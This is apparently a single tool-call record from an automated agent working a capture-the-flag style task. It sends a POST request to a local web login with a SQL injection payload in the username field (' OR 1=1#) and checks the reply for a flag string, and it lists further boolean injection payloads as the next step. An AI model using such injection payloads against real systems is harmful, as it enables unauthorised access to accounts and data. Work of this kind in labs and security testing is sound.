# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, retry if timeout","directly_call_identifier":"post_sqli_bool3","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=' OR 1=1# \u0026password=test","redirect-times":0,"regexp-match":"flag\\{[^}]+\\}","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32860/index.php"},"identifier":"post_sqli_bool3","next_movements":[{"id":"cover_remain_bool_payloads","op":"doing"}],"server_name":""}
```

